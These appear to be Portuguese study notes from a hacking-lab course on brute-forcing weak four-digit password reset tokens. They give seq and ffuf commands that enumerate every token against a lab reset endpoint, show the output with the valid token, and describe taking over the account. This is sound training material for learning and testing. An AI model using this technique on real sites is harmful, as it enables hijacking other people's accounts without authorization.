# Brute-Forcing Password Reset Tokens

Tags: Brute-Force Attacks
Página: 5

### Ataques a Tokens de Redefinição de Senha Fracos

Muitas aplicações web implementam uma funcionalidade de recuperação de senha para o caso de um usuário esquecer sua senha. Essa funcionalidade geralmente depende de um token de redefinição de senha de uso único, que é transmitido ao usuário, por exemplo, via SMS ou e-mail. O usuário pode então autenticar-se usando esse token, permitindo-lhe redefinir sua senha e acessar sua conta.

Um token de redefinição de senha fraco pode ser quebrado por força bruta ou previsto por um atacante para assumir a conta de uma vítima.

### Identificando Tokens Fracos de Redefinição

Tokens de redefinição (na forma de um código ou senha temporária) são dados secretos gerados por uma aplicação quando um usuário solicita uma redefinição de senha. O usuário pode então alterar sua senha apresentando o token de redefinição.

Como os tokens de redefinição de senha permitem que um atacante redefina a senha de uma conta sem conhecer a senha, eles podem ser usados como um vetor de ataque para assumir a conta de uma vítima se implementados incorretamente. Fluxos de redefinição de senha podem ser complicados, pois consistem em vários passos sequenciais; um fluxo básico de redefinição de senha é mostrado abaixo:

![Untitled](../../../../../../../../attachments/b75d6e8c-733b-4264-ae95-3fd8491f8e79/Untitled.png)

[](https://app.notion.comimage)

Para identificar tokens fracos de redefinição, geralmente precisamos criar uma conta na aplicação web alvo, solicitar um token de redefinição de senha e então analisá-lo. Neste exemplo, vamos supor que recebemos o seguinte e-mail de redefinição de senha:

```perl
Olá,

Recebemos um pedido para redefinir a senha associada à sua conta. Para prosseguir com a redefinição da sua senha, siga as instruções abaixo:

1. Clique no seguinte link para redefinir sua senha: Clique

2. Se o link acima não funcionar, copie e cole o seguinte URL no seu navegador: http://weak_reset.htb/reset_password.php?token=7351

Observe que este link expirará em 24 horas, portanto, complete o processo de redefinição de senha o mais rápido possível. Se você não solicitou uma redefinição de senha, desconsidere este e-mail.

Obrigado.
```

Como podemos ver, o link de redefinição de senha contém o token de redefinição no parâmetro GET `token`. Neste exemplo, o token é `7351`. Dado que o token consiste apenas em um número de 4 dígitos, existem apenas 10.000 valores possíveis. Isso nos permite sequestrar as contas dos usuários solicitando uma redefinição de senha e então quebrando o token por força bruta.

### Ataque a Tokens Fracos de Redefinição

Usaremos `ffuf` para fazer força bruta em todos os possíveis tokens de redefinição. Primeiro, precisamos criar uma lista de palavras com todos os possíveis tokens de 0000 a 9999, o que podemos fazer com `seq`:

```bash
Gabriel D@htb[/htb]$ seq -w 0 9999 > tokens.txt
```

A flag `-w` preenche todos os números com zeros à esquerda, o que podemos verificar olhando as primeiras linhas do arquivo de saída:

```bash
Gabriel D@htb[/htb]$ head tokens.txt
0000
0001
0002
0003
0004
0005
0006
0007
0008
0009
```

Assumindo que há usuários atualmente no processo de redefinição de suas senhas, podemos tentar quebrar todos os tokens de redefinição ativos. Se quisermos atacar um usuário específico, devemos primeiro enviar um pedido de redefinição de senha para esse usuário para criar um token de redefinição. Em seguida, podemos especificar a lista de palavras no `ffuf` para fazer força bruta em todos os tokens de redefinição ativos:

```bash
Gabriel D@htb[/htb]$ ffuf -w ./tokens.txt -u http://weak_reset.htb/reset_password.php?token=FUZZ -fr "The provided token is invalid"
```

**Resultado:**

```yaml
[Status: 200, Size: 2667, Words: 538, Lines: 90, Duration: 1ms]
    * FUZZ: 6182
```

Ao especificar o token de redefinição no parâmetro GET `token` no endpoint `/reset_password.php`, podemos redefinir a senha da conta correspondente, permitindo-nos assumir a conta:

![Untitled](../../../../../../../../attachments/79991f81-7d68-4ef9-85cf-5dbdd55e9129/Untitled.png)